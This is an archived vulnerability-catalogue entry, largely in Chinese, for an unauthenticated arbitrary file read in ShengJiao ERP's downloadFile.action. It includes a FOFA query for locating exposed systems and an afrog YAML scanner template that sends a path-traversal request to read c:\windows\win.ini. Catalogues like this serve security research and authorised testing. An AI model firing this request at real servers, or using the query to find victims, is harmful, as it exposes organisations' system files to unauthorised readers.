---
title: 'shengjiao-erp-downloadfile-fileread: ShengJiao ERP downloadFile.action Arbitrary File Read'
cve: ''
severity: 高危
type: ''
vendor: ''
product: ShengjiaoERP
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/shengjiao-erp-downloadfile-fileread.yaml
biupoc_url: https://poc.biu.life/ti/ieFz_lFryoQAortBDIdHuNq7tafIVzlZAJ8_OF4sSoVXWoqI5b3HBukaIkw9cDALwMkm3LFDBS0lSYZDXoJz-kARFDzbloRXWtGSmq6Iu4S48BN4EU7lqcoYS_6casSW9pQ
references:
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E5%9C%A3%E4%B9%94ERP/%E5%9C%A3%E4%B9%94ERP%E7%B3%BB%E7%BB%9FdownloadFile.action%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
- https://blog.csdn.net/2303_77176437/article/details/144506822
- https://cn-sec.com/archives/3638342.html
- https://www.wlaqsys.com/archives/12992
- https://wiki.shikangsi.com/post/5390/
---

# shengjiao-erp-downloadfile-fileread: ShengJiao ERP downloadFile.action Arbitrary File Read

> 数据来源：[BiuPoC](https://poc.biu.life/ti/ieFz_lFryoQAortBDIdHuNq7tafIVzlZAJ8_OF4sSoVXWoqI5b3HBukaIkw9cDALwMkm3LFDBS0lSYZDXoJz-kARFDzbloRXWtGSmq6Iu4S48BN4EU7lqcoYS_6casSW9pQ) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：ShengjiaoERP
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

ShengJiao ERP System downloadFile.action has an arbitrary file read vulnerability.Unauthenticated attackers can exploit this vulnerability to read important system files.FOFA: app="圣乔-ERP系统"

## PoC

```yaml
id: shengjiao-erp-downloadfile-fileread
info:
  name: ShengJiao ERP downloadFile.action Arbitrary File Read
  author: ZacharyZcR
  severity: high
  verified: false
  description: |
    ShengJiao ERP System downloadFile.action has an arbitrary file read vulnerability.
    Unauthenticated attackers can exploit this vulnerability to read important system files.
    FOFA: app="圣乔-ERP系统"
  reference:
    - https://github.com/wy876/POC/blob/main/%E5%9C%A3%E4%B9%94ERP/%E5%9C%A3%E4%B9%94ERP%E7%B3%BB%E7%BB%9FdownloadFile.action%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
  tags: shengqiao,erp,lfi,fileread
  created: 2024/12/31

rules:
  r0:
    request:
      method: GET
      path: /erp/wap/../downloadFile.action?absolutePath=true&file=c:\\windows\\win.ini
    expression: response.status == 200 && response.body.bcontains(b'for 16-bit app support')
expression: r0()
```

独立文件：[`pocs/2025/2025_shengjiao-erp-downloadfile-fileread-shengjiao-erp-downloadfile-action-arbitrary-file-read.yaml`](../../pocs/2025/2025_shengjiao-erp-downloadfile-fileread-shengjiao-erp-downloadfile-action-arbitrary-file-read.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/shengjiao-erp-downloadfile-fileread.yaml
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E5%9C%A3%E4%B9%94ERP/%E5%9C%A3%E4%B9%94ERP%E7%B3%BB%E7%BB%9FdownloadFile.action%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
- https://blog.csdn.net/2303_77176437/article/details/144506822
- https://cn-sec.com/archives/3638342.html
- https://www.wlaqsys.com/archives/12992
- https://wiki.shikangsi.com/post/5390/
